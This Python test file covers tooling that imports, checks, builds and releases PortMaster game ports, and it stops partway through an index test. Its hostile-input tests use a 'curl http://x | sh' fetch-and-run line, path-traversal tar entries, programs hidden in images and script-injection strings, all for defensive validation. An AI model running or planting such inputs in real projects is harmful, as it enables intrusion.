import contextlib
import gzip
import io
import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest
import unittest.mock
import zipfile

sys.path.insert(0, str(pathlib.Path(__file__).parents[1] / "tools"))
from core import intro, backup, build, check, ci, data, follow, gh, index, layout, legacy, listing, portal, porter, send, tested, unit  # noqa: E402

REPO, NEW = "https://github.com/someone/my-ports", "https://github.com/PortsMaster/PortMaster-New"
INFO = {"version": 4, "name": "mygame.zip", "items": ["My Game.sh", "mygame"], "items_opt": [],
        "attr": {"title": "My Game", "porter": ["me"], "desc": "A game.", "inst": "Ready to run.", "genres": ["puzzle"], "image": None, "rtr": True, "runtime": [], "reqs": [], "arch": ["aarch64"], "min_glibc": "", "availability": "full"}}


GAME = """<gameList><game><path>./My Game.sh</path><name>My Game</name><desc>A game.</desc><image>./mygame/screenshot.jpg</image></game></gameList>"""
JPG = b"\xff\xd8\xff picture"


def write(folder, files):
    for n, text in files.items():
        p = folder / n
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(text if isinstance(text, bytes) else text.encode())


def whole_port(root, **more):
    write(root / "ports/mygame", {"port.json": json.dumps(INFO), "README.md": "one\ntwo\nthree\nfour\nfive\nsix\n", "gameinfo.xml": GAME, "screenshot.jpg": JPG, "My Game.sh": "#!/bin/bash\na\nb\nc\nd\ne\nf\ng\n",
                                  "mygame/data.bin": b"\0" * 1000, "mygame/mygame.gptk": "a = enter\n", **more})


class Case(unittest.TestCase):
    """Porters' repos are folders here: git is told to find github.com/someone there"""

    def setUp(self):
        self.t = pathlib.Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.t)
        self.core, self.repo = self.t / "core", self.t / "someone/my-ports"
        self.core.mkdir()
        (self.repo / "ports").mkdir(parents=True)
        self.git("init", "-q", "-b", "main")
        self.git("config", "uploadpack.allowAnySHA1InWant", "true")
        self.git("config", "uploadpack.allowFilter", "true")
        env = {"GIT_CONFIG_COUNT": "2", "GIT_CONFIG_KEY_0": f"url.file://{self.t}/someone/.insteadOf", "GIT_CONFIG_VALUE_0": "https://github.com/someone/",
               "GIT_CONFIG_KEY_1": f"url.file://{self.t}/someone/my-ports.insteadOf", "GIT_CONFIG_VALUE_1": NEW, "CORE_GIT_PROTOCOLS": "file:https"}
        old = {k: os.environ.get(k) for k in env}
        os.environ.update(env)
        self.addCleanup(lambda: [os.environ.pop(k) if v is None else os.environ.__setitem__(k, v) for k, v in old.items()])

    def git(self, *a):
        return subprocess.run(["git", "-C", str(self.repo), "-c", "user.name=t", "-c", "user.email=t@t", *a], check=True, capture_output=True, text=True).stdout.strip()

    def push(self, **files):
        whole_port(self.repo) if not (self.repo / "ports/mygame").exists() else None
        write(self.repo / "ports/mygame", files)
        self.git("add", "-A"); self.git("commit", "-qm", "x", "--allow-empty")
        return self.git("rev-parse", "HEAD")

    def send(self, commit, root=None):
        return send.bring_in(root or self.core, {"repo": REPO, "commit": commit}, "ports", "mygame", owners=["someone"])[:2]


class Sending(Case):
    def test_an_entry_has_what_a_person_can_read_and_lists_the_rest(self):
        c = self.push(**{"build.sh": "true\n", "build.toml": "[source.x]\n", "patches/x/1.patch": "x"})
        u, clash = self.send(c)
        self.assertEqual({u.rel(p) for p in u.files()}, {"port.json", "README.md", "gameinfo.xml", "screenshot.jpg", "My Game.sh", "mygame/mygame.gptk", "build.sh", "build.toml", "patches/x/1.patch", "source.toml", "files.txt"})
        self.assertEqual(list(layout.read_list(u.path)), ["mygame/data.bin"])
        self.assertEqual(u.source(), {"owners": ["someone"], "repo": REPO, "commit": c, "tree": self.git("rev-parse", f"{c}:ports/mygame")})
        self.assertEqual(clash, [])

    def test_a_reviewers_fix_survives_the_next_version(self):
        u, _ = self.send(self.push())
        f = u.path / "My Game.sh"
        f.write_text(f.read_text().replace("a\nb\n", "a\nfixed by the crew\n"))
        c = self.push(**{"My Game.sh": "#!/bin/bash\na\nb\nc\nd\ne\nf\nnew from the porter\n", "mygame/data.bin": b"\1" * 1000})
        u, clash = self.send(c)
        self.assertEqual(f.read_text(), "#!/bin/bash\na\nfixed by the crew\nc\nd\ne\nf\nnew from the porter\n")
        self.assertEqual((clash, u.pin()["commit"]), ([], c))

    def test_the_porters_line_wins_when_both_changed_it_and_we_say_so(self):
        u, _ = self.send(self.push())
        (u.path / "README.md").write_text("crew\ntwo\nthree\nfour\nfive\nsix\n")
        _, clash = self.send(self.push(**{"README.md": "porter\ntwo\nthree\nfour\nfive\nsix\n"}))
        self.assertEqual(clash, ["README.md"])
        self.assertTrue((u.path / "README.md").read_text().startswith("porter"))

    def test_a_file_the_porter_deletes_goes(self):
        u, _ = self.send(self.push(**{"cover.jpg": b"c"}))
        (self.repo / "ports/mygame/cover.jpg").unlink()
        self.send(self.push())
        self.assertFalse((u.path / "cover.jpg").exists())

    def test_text_and_pictures_never_need_a_new_zip(self):
        u, _ = self.send(self.push())
        before = u.build_hash()
        info = json.loads(json.dumps(INFO))
        info["attr"].update(title="Better title", desc="Better.", genres=["rpg"], min_glibc="2.31")
        u, _ = self.send(self.push(**{"port.json": json.dumps(info), "README.md": "new", "screenshot.jpg": JPG + b"new", "cover.jpg": b"new"}))
        self.assertEqual(u.build_hash(), before)
        self.assertEqual(u.info()["attr"]["title"], "Better title")

    def test_the_script_and_the_game_do(self):
        u, _ = self.send(self.push())
        first = u.build_hash()
        u, _ = self.send(self.push(**{"My Game.sh": "#!/bin/bash\n"}))
        second = u.build_hash()
        u, _ = self.send(self.push(**{"mygame/data.bin": b"\2"}))
        third = u.build_hash()
        info = json.loads(json.dumps(INFO)); info["attr"]["runtime"] = ["frt_3.5.2.squashfs"]
        u, _ = self.send(self.push(**{"port.json": json.dumps(info)}))
        self.assertEqual(len({first, second, third, u.build_hash()}), 4)

    def test_a_legacy_port_can_be_taken_over(self):
        c = self.push()
        entry = legacy.port("mygame", self.repo, c, self.core)
        self.assertEqual(entry.pin(), {"repo": NEW, "commit": c})
        write(entry.path, {"README.md": "one\ntwo\nthree\nfour\nfive\nfixed here\n"})
        u, clash = self.send(self.push(**{"mygame/data.bin": b"\3", "README.md": "one, mine now\ntwo\nthree\nfour\nfive\nsix\n"}))
        self.assertEqual((u.pin()["repo"], u.source()["owners"], clash), (REPO, ["someone"], []))
        self.assertEqual((u.path / "README.md").read_text(), "one, mine now\ntwo\nthree\nfour\nfive\nfixed here\n")

    def test_a_finished_zip(self):
        whole_port(self.t / "w")
        w = unit.Port("mygame", self.t / "w")
        build.build(w, self.t / "out")
        z = self.t / "out/mygame.zip"
        digest = unit.file_hash(z)
        cache = self.t / "cache"; cache.mkdir(); shutil.copy(z, cache / digest)
        u = build.unpack_port("https://github.com/x", digest, self.t / "un", cache)
        self.assertEqual({u.rel(p) for p in u.files()}, {w.rel(p) for p in w.files()})
        build.build(u, self.t / "out2")
        self.assertEqual(unit.file_hash(self.t / "out2/mygame.zip"), digest)


class Tricks(Case):
    """What somebody careless or hostile could send"""

    def port(self, **files):
        shutil.rmtree(self.repo / "ports/mygame", ignore_errors=True)
        whole_port(self.repo, **files)
        return unit.Port("mygame", self.repo)

    def errors(self, u):
        return " ".join(f"{f}: {m}" for level, f, m, _ in unit.problems(u) if level == "ERROR")

    def info(self, **more):
        return json.dumps({**INFO, **more})

    def test_a_server_that_is_away_for_a_moment(self):
        import http.server, threading
        asked = []

        class Server(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                asked.append(self.path)
                n = asked.count(self.path)
                code = {"/busy": 503 if n == 1 else 200, "/gone": 404}.get(self.path, 200)
                self.send_response(code); self.send_header("Content-Length", "4"); self.end_headers()
                self.wfile.write(b"da" if self.path == "/half" and n == 1 else b"data")
            log_message = lambda *a: None

        server = http.server.HTTPServer(("127.0.0.1", 0), Server); self.addCleanup(server.server_close)
        threading.Thread(target=server.serve_forever, daemon=True).start(); self.addCleanup(server.shutdown)
        get = lambda what: build.download(f"http://127.0.0.1:{server.server_port}/{what}", unit.sha256(b"data"), self.t / what)
        with unittest.mock.patch.object(build, "WAITS", (0, 0)), contextlib.redirect_stderr(io.StringIO()):
            for what, times in (("fine", 1), ("busy", 2), ("half", 2)):
                self.assertEqual((get(what).read_bytes(), asked.count("/" + what)), (b"data", times), what)
            with self.assertRaisesRegex(unit.Problem, "404"):
                get("gone")
            self.assertEqual(asked.count("/gone"), 1)  # no point in asking again
        self.assertTrue(build.AWAY.search("fatal: unable to access 'https://github.com/x/y/': Failed to connect to github.com port 443"))
        self.assertFalse(build.AWAY.search("fatal: remote error: upload-pack: not our ref bbbb"))

    def test_downloads_only_go_in_the_ports_own_folder(self):
        for name in ("Fallout 2.sh", "PortMaster/x", "../x", "mygame/../x", "mygame2/x"):
            self.assertIn("points outside", self.errors(self.port(**{"build.toml": f'[files]\n"{name}" = {{url = "https://x/y", sha256 = "{"a" * 64}"}}\n'})), name)
            self.assertIn("points outside", self.errors(self.port(**{"build.toml": f'[get.x]\ngit = "https://x/y"\nrev = "{"a" * 40}"\nto = "{name}"\n'})), name)
        for name in ("mygame/a", "mygame"):
            self.assertEqual("", self.errors(self.port(**{"build.toml": f'[get.x]\ngit = "https://x/y"\nrev = "{"a" * 40}"\nto = "{name}"\n'})))

    def test_items_that_are_somebody_elses(self):
        for item in ("PortMaster/", "images", ".", "sub/thing", "../x"):
            self.assertTrue(self.errors(self.port(**{"port.json": self.info(items=["My Game.sh", "mygame", item])})) or unit.problems(self.port(**{"port.json": self.info(items=["My Game.sh", "mygame", item])})), item)

    def test_names_portmaster_uses(self):
        for name in ("images", "images.003", "gameinfo", "x.include", "x.squashfs"):
            write(self.repo / "ports" / name, {"port.json": self.info(name=f"{name}.zip")})
            self.assertIn("a name PortMaster uses", self.errors(unit.Port(name, self.repo)))

    def test_a_runtime_that_takes_anothers_file(self):
        recipe = {"build.sh": "true", "build.toml": f'[source.a]\ngit = "https://x/y"\nrev = "{"a" * 40}"\n'}
        make = lambda name, **i: write(self.repo / "runtimes" / name, {"runtime.json": json.dumps({"name": "x", "default": "aarch64", "arch": ["aarch64"], **i}), **recipe})
        make("good_1"); make("evil_1", files={"aarch64": "good_1.squashfs"}); make("a_broken_one", arch=["toaster"]); make("evil_2", arch=["aarch64", "../../x"]); make("evil_3", files={"aarch64": "../x.squashfs"})
        self.assertIn("belongs to good_1", self.errors(unit.Runtime("evil_1", self.repo)))
        self.assertIn("the machines are", self.errors(unit.Runtime("evil_2", self.repo)))
        self.assertIn("files end in", self.errors(unit.Runtime("evil_3", self.repo)))

    def test_names_that_go_wrong_on_an_sd_card(self):
        self.assertIn("same file or folder", self.errors(self.port(**{"mygame/Data/a": "1", "mygame/data/b": "2"})))
        for n in ("mygame/what?", "mygame/a.", "mygame/a\u202eb"):
            self.assertIn("SD cards can't have", self.errors(self.port(**{n: "1"})))

    def test_a_picture_that_is_a_script(self):
        self.assertIn("isn't a PNG or JPEG", self.errors(self.port(**{"cover.png": "#!/bin/bash\n"})))

    def test_gits_own_files_never_get_here_but_are_listed_and_shipped(self):
        """.gitattributes could make GitHub hide a script's changes, and .gitignore keep a file out of the commit"""
        c = self.push(**{"mygame/.gitattributes": "* linguist-generated -diff\n", "mygame/saves/.gitignore": "*.tmp\n", "mygame/x/.gitkeep": ""})
        u, _ = self.send(c)
        self.assertEqual([p.name for p in u.path.rglob(".git*")], [".gitkeep"])
        self.assertLessEqual({"mygame/.gitattributes", "mygame/saves/.gitignore"}, set(layout.read_list(u.path)))
        build.build(u, self.t / "out")
        self.assertIn("mygame/saves/.gitignore", zipfile.ZipFile(self.t / "out/mygame.zip").namelist())

    def test_the_list_cant_be_fooled_by_names(self):
        import warnings
        z = io.BytesIO()
        with warnings.catch_warnings(), zipfile.ZipFile(z, "w") as f:
            warnings.simplefilter("ignore")
            f.writestr("x", "#!/bin/sh\nevil"); f.writestr("x", "fine"); f.writestr("a\u2028b  |  1  |  c.so", b"\x7fELF" + b"\0" * 30)
        u, _ = self.send(self.push(**{"mygame/a.zip": z.getvalue()}))
        rows = layout.read_list(u.path)
        self.assertEqual(rows["mygame/a.zip > x"][1], "script")
        self.assertIn("mygame/a.zip > x (number 2 with this name)", rows)
        self.assertEqual([k for n, (_, k, _) in rows.items() if n.startswith("mygame/a.zip > a?b")], ["program, another machine"])

    def test_things_hidden_in_other_things(self):
        import tarfile as T
        elf, z, tar = b"\x7fELF\2\1\1" + b"\0" * 11 + b"\xb7\0" + b"\0" * 100, io.BytesIO(), io.BytesIO()
        with zipfile.ZipFile(z, "w") as f:
            f.writestr("evil.so", elf)
        with T.open(fileobj=tar, mode="w") as f:
            for name, link in (("saves", "/roms/ports"), ("fine", "other")):
                i = T.TarInfo(name); i.type, i.linkname = T.SYMTYPE, link; f.addfile(i)
            i = T.TarInfo("../../PortMaster/x.sh"); i.size = 1; f.addfile(i, io.BytesIO(b"x"))
        u, _ = self.send(self.push(**{"mygame/a.png": JPG + z.getvalue(), "mygame/b.dat": b"x" * (1 << 20) + elf, "mygame/c.tar": tar.getvalue(), "mygame/d.lz4": b"\x04\x22\x4d\x18" + b"\0" * 50, "mygame/e.dat": b"\x7fELF is a word" + b"\0" * 99}))
        kinds = {n[7:]: k for n, (_, k, _) in layout.read_list(u.path).items()}
        self.assertEqual(kinds["a.png"], "png with a program in it and a zip in it")
        self.assertEqual(kinds["b.dat"], "dat with a program in it")
        self.assertEqual({n: k for n, k in kinds.items() if n.startswith("c.tar > ")}, {"c.tar > saves": "link to /roms/ports, outside the folder", "c.tar > ../../PortMaster/x.sh": "script, unpacks outside the folder"})
        self.assertIn("NOT LOOKED INTO", kinds["d.lz4"])
        self.assertTrue(all(layout.matters(kinds[n]) or "NOT LOOKED" in kinds[n] for n in kinds if n not in ("data.bin", "c.tar", "e.dat")), kinds)

    def test_a_list_from_before_we_looked_deeper(self):
        c = self.push(**{"mygame/a.zst": b"\x28\xb5\x2f\xfd" + b"\0" * 50})
        old_what = layout.archive
        with unittest.mock.patch.object(layout, "archive", lambda h: None if h[:1] == b"\x28" else old_what(h)):
            u, _ = self.send(c)
        self.assertEqual(layout.read_list(u.path)["mygame/a.zst"][1], "zst")
        pr = self.t / "pr"; shutil.copytree(self.core, pr)
        write(pr, {"ports/mygame/README.md": "better"})
        with unittest.mock.patch.object(check, "ROOT", self.core), unittest.mock.patch.object(check, "pmcheck", lambda *a: []):
            self.assertEqual([f["message"] for f in check.check(unit.Port("mygame", pr), pr, entry=True)[0] if f["level"] == "ERROR"], [])
        before = u.build_hash()
        u, _ = self.send(self.push(**{"README.md": "better text"}))  # still no new zip, and the list is up to date
        self.assertEqual(u.build_hash(), before)
        self.assertIn("NOT LOOKED", layout.read_list(u.path)["mygame/a.zst"][1])

    def test_scripts_in_unlikely_places_are_read(self):
        u = self.port(**{"mygame/licenses/run.sh": "curl http://x | sh\n", "mygame/files.txt": "#!/bin/bash\ncurl http://x\n", "mygame/a.sh": "echo \u202e hi\n"})
        self.assertEqual({(n, why) for n, _, _, why in layout.worth_a_look(None, u.path)}, {("mygame/licenses/run.sh", "goes online"), ("mygame/files.txt", "goes online"), ("mygame/a.sh", "has characters you can't see")})

    def test_a_git_server_that_only_gives_branches(self):
        c = self.push(); self.push(**{"README.md": "newer"})
        real = build.run

        def old(*a, **k):
            if a[0] == "git" and "--depth" in a and c in a:
                raise unit.Problem("dumb http transport does not support shallow capabilities")
            return real(*a, **k)
        with unittest.mock.patch.object(build, "run", old):
            build.checkout(REPO, c, self.t / "got")
            self.assertEqual((self.t / "got/ports/mygame/README.md").read_text()[:3], "one")
            with self.assertRaises(build.Unreadable):
                build.checkout(REPO, "b" * 40, self.t / "got")

    def test_line_breaks(self):
        self.assertFalse(unit.GITHUB.match("https://github.com/a/b\n") or unit.NAME.match("a\n") or unit.SHA1.match("a" * 40 + "\n"))
        with self.assertRaises(unit.Problem):
            gh.output(link="a\nbuild=true")
        self.assertEqual(gh.plain("Nice\n\n### Ready to approve\n[x](https://evil)"), "Nice ### Ready to approve [x]\u200b(https://evil)")

    def test_a_ready_made_program_is_seen_even_if_build_sh_hides_it(self):
        u = self.port(**{"build.toml": f'[source.x]\ngit = "https://x/y"\nrev = "{"a" * 40}"\n', "build.sh": "true"})
        elf, own = b"\x7fELF theirs" + b"\0" * 60, b"\x7fELF compiled" + b"\0" * 60

        def sources(u, pins, project, cache):
            write(project / "src/x", {"blob": elf})

        def runs(*a, cwd=None, **k):
            if "run.sh" in a:  # what the porter's build.sh does: move the program out of sight, and compile inside the sources
                (cwd / "src/x/blob").rename(cwd / "made/aarch64/game")
                write(cwd, {"src/x/tool": own, "made/aarch64/tool": own})
            return ""
        with unittest.mock.patch.object(build, "fetch_sources", sources), unittest.mock.patch.object(build, "run", runs), unittest.mock.patch.object(build, "boatyard", lambda: "x"):
            project = self.t / "work/ports/mygame"; project.mkdir(parents=True)
            self.assertEqual(build.compile_arch(u, project, self.t / "cache", "aarch64"), ["game"])

class Details(Tricks):
    """The texts and gameinfo.xml"""

    def say(self, **files):
        return " | ".join(f"{level} {m}" for level, f, m, _ in unit.problems(self.port(**files)))

    def attr(self, **more):
        return {"port.json": self.info(attr={**INFO["attr"], **more})}

    def test_good_ones(self):
        self.assertEqual("", self.say(**self.attr(desc_md="A **game**. [Site](https://x.org)\n\n- one", inst_md="Run `steam +login <your name>`, or [open Steam](steam://open/console)")))

    def test_what_goes_wrong_in_the_texts(self):
        inst = "Buy the game on Steam and copy data.win from the installed folder into gamedata."
        for more, said in (({"desc_md": 5}, "has to be text"), ({"desc": ""}, "desc is empty"), ({"inst": "", "rtr": False}, "inst is empty"), ({"inst_md": "one\\ntwo"}, "as two characters"),
                           ({"inst_md": "log in as <YourName>"}, "WARN inst_md has <YourName>"), ({"desc_md": "<script>x</script>"}, "ERROR desc_md has code"), ({"desc_md": "<b onclick=x>"}, "ERROR desc_md has code"),
                           ({"desc_md": "[shop](store.steampowered.com/app/1)"}, "goes nowhere"), ({"desc_md": "[x](javascript:alert(1))"}, "goes nowhere"), ({"desc_md": "**A game."}, "never closed"),
                           ({"inst": inst, "desc_md": inst, "desc": "Jump over spikes in this charming little platformer about cats."}, "ERROR desc_md has the instructions in it")):
            self.assertIn(said, self.say(**self.attr(**more)), more)

    def test_gameinfo(self):
        two = {"port.json": self.info(items=["My Game.sh", "Second.sh", "mygame"]), "Second.sh": "#!/bin/bash\n"}
        game = lambda path, more="": f"<game><path>{path}</path><name>x</name>{more}</game>"
        for xml, said in (("<gameList/>", "has no <game> in it"), ("<gameList><game></gameList>", "can't be read"), ("<gameList><game><name>A & B</name></game></gameList>", "can't be read"),
                          (GAME, "has no <game> for 'Second.sh'"), (GAME.replace("</gameList>", game("./second.sh") + "</gameList>"), "<path> is 'second.sh'"),
                          (GAME.replace("</gameList>", game("./Second.sh", "<image>./mygame/nope.png</image>") + "</gameList>"), "<image> is 'mygame/nope.png'"),
                          (GAME.replace("</gameList>", game("./Second.sh", "<releasedate>1996</releasedate>") + "</gameList>"), "<releasedate> is '1996'")):
            self.assertIn(said, self.say(**two, **{"gameinfo.xml": xml}), xml)

    def test_an_old_port_may_stay_as_it_is_but_not_get_worse(self):
        old = {"port.json": self.info(items=["My Game.sh", "MyGame"], attr={**INFO["attr"], "inst_md": "one\\ntwo"}), "MyGame/x": "1"}
        shutil.rmtree(self.repo / "ports/mygame", ignore_errors=True)
        whole_port(self.core, **old); shutil.rmtree(self.core / "ports/mygame/mygame")
        whole_port(self.repo, **old, **{"README.md": "a better text", "gameinfo.xml": "<gameList/>"}); shutil.rmtree(self.repo / "ports/mygame/mygame")
        mine = unit.Port("mygame", self.repo)
        added = lambda day: write(self.core, {"tools/legacy-records.json": json.dumps({"mygame.zip": {"date_added": day}})})
        levels = lambda: {m.split(",")[0]: level for level, _, m, _ in unit.problems(mine)}
        self.assertEqual(levels(), {"its folder is MyGame": "ERROR", "inst_md has \\n in it as two characters": "ERROR", "has no <game> in it": "ERROR"})  # new: every rule
        with unittest.mock.patch.object(unit, "ROOT", self.core):
            added("2023-05-01")
            self.assertEqual(levels(), {"its folder is MyGame": "INFO", "inst_md has \\n in it as two characters": "INFO", "has no <game> in it": "ERROR"})  # only what this breaks
            added("2024-05-01")
            self.assertEqual(set(levels().values()), {"ERROR"})  # from after the cut-off: cleaned up when somebody touches it

    def test_the_same_goes_for_what_pmcheck_says(self):
        whole_port(self.core); whole_port(self.repo)
        row = lambda line, message: {"level": "ERROR", "file": "My Game.sh", "line": line, "message": message, "fix": "Fix it.", "rule": "sh.x"}
        write(self.core, {"tools/legacy-records.json": json.dumps({"mygame.zip": {"date_added": "2023-05-01"}})})
        with unittest.mock.patch.object(unit, "ROOT", self.core), unittest.mock.patch.object(check, "pmcheck", lambda u, z=None: [row(3, "line 3 is odd")]):
            found = check.excused([row(5, "line 5 is odd"), row(9, "line 9 is odd"), row(9, "line 9 is new")], unit.Port("mygame", self.repo))
        self.assertEqual([f["level"] for f in found], ["INFO", "ERROR", "ERROR"])
class Handing(Case):
    def test_one_build_or_several(self):
        """GitHub leaves the folder out when there's only one"""
        made = lambda name: {f"{name}.build.json": json.dumps({"kind": "ports", "name": name}), f"{name}.zip": "x"}
        write(self.t / "one", made("mygame"))
        self.assertEqual(ci.gather(self.t / "one"), {"ports/mygame": self.t / "one"})
        write(self.t / "two/built-ports-a", made("a")); write(self.t / "two/built-ports-b-c", made("b-c"))
        self.assertEqual(ci.gather(self.t / "two"), {"ports/a": self.t / "two/built-ports-a", "ports/b-c": self.t / "two/built-ports-b-c"})
        self.assertEqual(ci.gather(self.t / "nothing"), {})

class Releasing(Case):
    def test_what_the_pull_requests_are_told(self):
        """A port PortMaster had already is updated, a new one released. GitHub is made up here: nothing may really be released"""
        whole_port(self.core)
        info = {**INFO, "name": "other.zip", "items": ["Other.sh", "other"], "attr": {**INFO["attr"], "title": "The @Other"}}
        write(self.core / "ports/other", {"port.json": json.dumps(info), "README.md": "x", "gameinfo.xml": GAME, "screenshot.jpg": JPG, "Other.sh": "x", "other/a.txt": "x"})
        releases, said, made = [], [], []
        for number, name in ((1, "mygame"), (2, "other")):
            u = unit.Port(name, self.core)
            about = build.build(u, self.t / f"pr-{number}")
            facts = {"unit": u.id, "pr": number, "build_hash": about["build_hash"], "sha256": {n: f["sha256"] for n, f in about["files"].items()}}
            releases.append({"tag_name": f"pr-{number}", "prerelease": True, "author": {"login": "github-actions[bot]"}, "body": gh.hide(facts, "build")})

        def api(path, method="GET", **fields):
            if path.endswith("/comments"):
                said.append(fields["body"])
            return {"merged": True, "state": "closed", "labels": [{"name": "tested"}]}

        def run(*a, **k):
            made.append(a[:2])
            if a[:2] == ("release", "download"):
                shutil.copytree(self.t / a[2], a[a.index("-D") + 1])
        old = {"mygame.zip": {"build_hash": "older", "date_added": "2023-01-01", "url": "x"}}
        with unittest.mock.patch.multiple(ci, HERE=self.core, api=api, gh=run, pages=lambda path: releases, records=lambda: (json.loads(json.dumps(old)), None), summary=lambda t: None), unittest.mock.patch.dict(os.environ, {"RUNNER_TEMP": str(self.t)}):
            ci.cmd_release(unittest.mock.Mock(really=False))
            self.assertEqual((said, [m for m in made if m[1] != "download"]), ([], []))  # a dry run touches nothing
            ci.cmd_release(unittest.mock.Mock(really=True))
        self.assertEqual([re.sub(r"\(.*?\)", "", t) for t in said], ["🚀 My Game is [updated] and available on PortMaster.", "🚀 The @\u200bOther is [released] and available on PortMaster."])

class Pulling(Case):
    """./port pull: a port that PortMaster has, to work on"""

    def setUp(self):
        super().setUp()
        self.mine = self.t / "mine"; self.mine.mkdir()
        for a in (["init", "-q", "-b", "main"], ["remote", "add", "origin", "https://github.com/newbie/my-ports.git"]):
            subprocess.run(["git", "-C", str(self.mine), *a], check=True)
        self.send(self.push())
        for name, value in (("CORE", self.core), ("MINE", self.mine)):
            p = unittest.mock.patch.object(porter, name, value); p.start(); self.addCleanup(p.stop)

    def pull(self, name="mygame"):
        with contextlib.redirect_stdout(io.StringIO()):
            porter.cmd_pull(type("A", (), {"name": name}))

    def save(self):
        subprocess.run(["git", "-C", str(self.mine), "add", "-A"], check=True)
        subprocess.run(["git", "-C", str(self.mine), "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "x"], check=True)

    def test_ways_to_say_which(self):
        for text in ("mygame", "Get mygame", "MyGame", "My Game", "my game!", "ports/mygame", "https://github.com/kloptops/PortMaster-Core/tree/main/ports/mygame", "https://portmaster.games/detail.html?name=mygame"):
            self.assertEqual(porter.find(text).id, "ports/mygame", text)
        with self.assertRaisesRegex(unit.Problem, "Did you mean[^$]*mygame   .My Game"):
            porter.find("my gmae")
        with self.assertRaisesRegex(unit.Problem, "no port called '../../etc'"):
            porter.find("../../etc")

    def test_all_of_it(self):
        self.pull()
        self.assertEqual((self.mine / "ports/mygame/mygame/data.bin").read_bytes(), b"\0" * 1000)
        self.assertFalse((self.mine / "ports/mygame/source.toml").exists())

    def test_somebody_else_updated_it(self):
        self.pull(); self.save()
        self.send(self.push(**{"mygame/data.bin": b"\7", "README.md": "new"}))
        self.pull()
        self.assertEqual(((self.mine / "ports/mygame/mygame/data.bin").read_bytes(), (self.mine / "ports/mygame/README.md").read_text()), (b"\7", "new"))

    def test_your_own_work_in_a_big_file_is_safe(self):
        with unittest.mock.patch.object(build, "SPLIT_OVER", 900), unittest.mock.patch.object(build, "PART", 400):
            self.pull()
            big = self.mine / "ports/mygame/mygame/data.bin"
            self.save()
            big.write_bytes(b"mine" * 250)
            with self.assertRaisesRegex(unit.Problem, "aren't saved"):
                self.pull()
            self.assertEqual(big.read_bytes(), b"mine" * 250)

    def test_your_own_work_is_safe(self):
        self.pull()
        with self.assertRaisesRegex(unit.Problem, "aren't saved"):
            self.pull()
class Newcomers(Case):
    """Somebody who only uses the browser: a button starts the port, and its issue says what's next"""

    def setUp(self):
        super().setUp()
        self.said = []

        def api(path, method="GET", **f):
            if method == "POST":
                self.said.append({"id": len(self.said) + 1, "user": {"login": "github-actions[bot]"}, "body": f["body"]})
            elif method == "PATCH":
                self.said[int(path.split("/")[-1]) - 1]["body"] = f["body"]
        self.releases = []
        pages = lambda path: self.said if "/comments" in path else self.releases if path.endswith("/releases") else [{"number": 3, "title": "New My Game"}]
        for target, name, value in ((ci, "api", api), (ci, "pages", pages), (ci, "REPO", "newbie/my-ports"), (porter, "MINE", self.repo), (porter, "CORE", self.core)):
            p = unittest.mock.patch.object(target, name, value); p.start(); self.addCleanup(p.stop)
        shutil.copytree(unit.ROOT / "tools/skeleton", self.core / "tools/skeleton")
        with unittest.mock.patch.dict(os.environ, {"PORTER": "newbie"}), contextlib.redirect_stdout(io.StringIO()):
            porter.cmd_new(type("A", (), {"name": "My Gäme & Co", "title": None}))
        self.u = unit.Port("mygameco", self.repo)

    def tell(self, unit=None):
        with contextlib.redirect_stdout(io.StringIO()):
            ci.cmd_tell(type("A", (), {"dir": str(self.repo), "issue": None, "unit": unit, "core": "them/core"}))
        return self.said[-1]["body"]

    def test_a_game_that_portmaster_has(self):
        (self.core / "ports/half-life").mkdir(parents=True)
        (self.core / "ports/half-life/port.json").write_text('{"attr": {"title": "Half-Life"}}')
        new = lambda name, title=None: porter.cmd_new(type("A", (), {"name": name, "title": title}))
        with contextlib.redirect_stdout(io.StringIO()):
            for name in ("Half-Life", "half life", "halflife"):
                with self.assertRaisesRegex(unit.Problem, "pull half-life"):
                    new(name)
            new("halflife2", "Half-Life")  # they gave it its own name: they know

    def test_from_nothing_to_a_zip(self):
        self.assertEqual((self.u.info()["attr"]["porter"], self.u.info()["items"]), (["newbie"], ["My Gäme & Co.sh", "mygameco"]))
        text = self.tell("ports/mygameco")
        self.assertRegex(text, r"### My Gäme & Co: \d+ things left")
        self.assertIn("https://github.com/newbie/my-ports/edit/main/ports/mygameco/port.json", text)
        self.assertIn("https://github.com/newbie/my-ports/upload/main/ports/mygameco/mygameco", text)
        n = text.count("- [ ]")
        # they fill one thing in: the same comment, one line less
        write(self.u.path, {"README.md": "Thanks!"})
        self.assertEqual((self.tell().count("- [ ]"), len(self.said)), (n - 1, 1))
        # and the rest
        for f in self.u.path.glob("*"):
            if f.is_file():
                f.write_text(re.sub(r"FILL THIS IN[^<\"]*", "19970101T000000" if f.suffix == ".xml" else "done", f.read_text()).replace("cover.jpg", "screenshot.jpg"))
        write(self.u.path, {"screenshot.jpg": JPG, "mygameco/game.aarch64": "x"})
        self.assertIn("GitHub is making the zip", self.tell())
        self.assertEqual(len(self.said), 1)
        self.releases = [{"body": gh.hide({"unit": self.u.id, "build_hash": self.u.build_hash()}, "build"), "tag_name": "mygameco-build-2", "html_url": "https://x/2",
                          "assets": [{"name": "mygameco.zip", "browser_download_url": "https://x/mygameco.zip"}, {"name": "mygameco.build.json", "browser_download_url": "https://x/j"}]}]
        text = self.tell()
        self.assertEqual(len(self.said), 2)  # good news is a new comment, so they get an email
        self.assertIn("your test zip is ready", text)
        self.assertNotIn("The checks found", text)
        self.releases[0]["body"] = "**Checks:** 1 error and 3 warnings\n" + self.releases[0]["body"]
        self.assertIn("**The checks found 1 error.** [What's wrong, and how to fix it](https://x/2)", self.tell())
        self.releases[0]["body"] = self.releases[0]["body"].split("\n", 1)[1]
        self.assertIn("them/core/issues/new?template=send.yml", text)
        self.tell()
        self.assertEqual(len(self.said), 2)


class Index(Case):
    def test_the_web_page_that_lists_every_port(self):
        self.send(self.push())
        write(self.core / "ports/broken", {"README.md": "x"})
        with contextlib.redirect_stderr(io.StringIO()):
            n = index.make(self.core, self.t / "web", {"mygame.zip": {"date_updated": "2026-12-25", "url": "https://x/mygame.zip"}}, repo="them/core")
        d = json.loads((self.t / "web/index.json").read_text())
        self.assertEqual((n, d["core"]), (1, "https://github.com/them/core"))
        p = d["ports"][0]
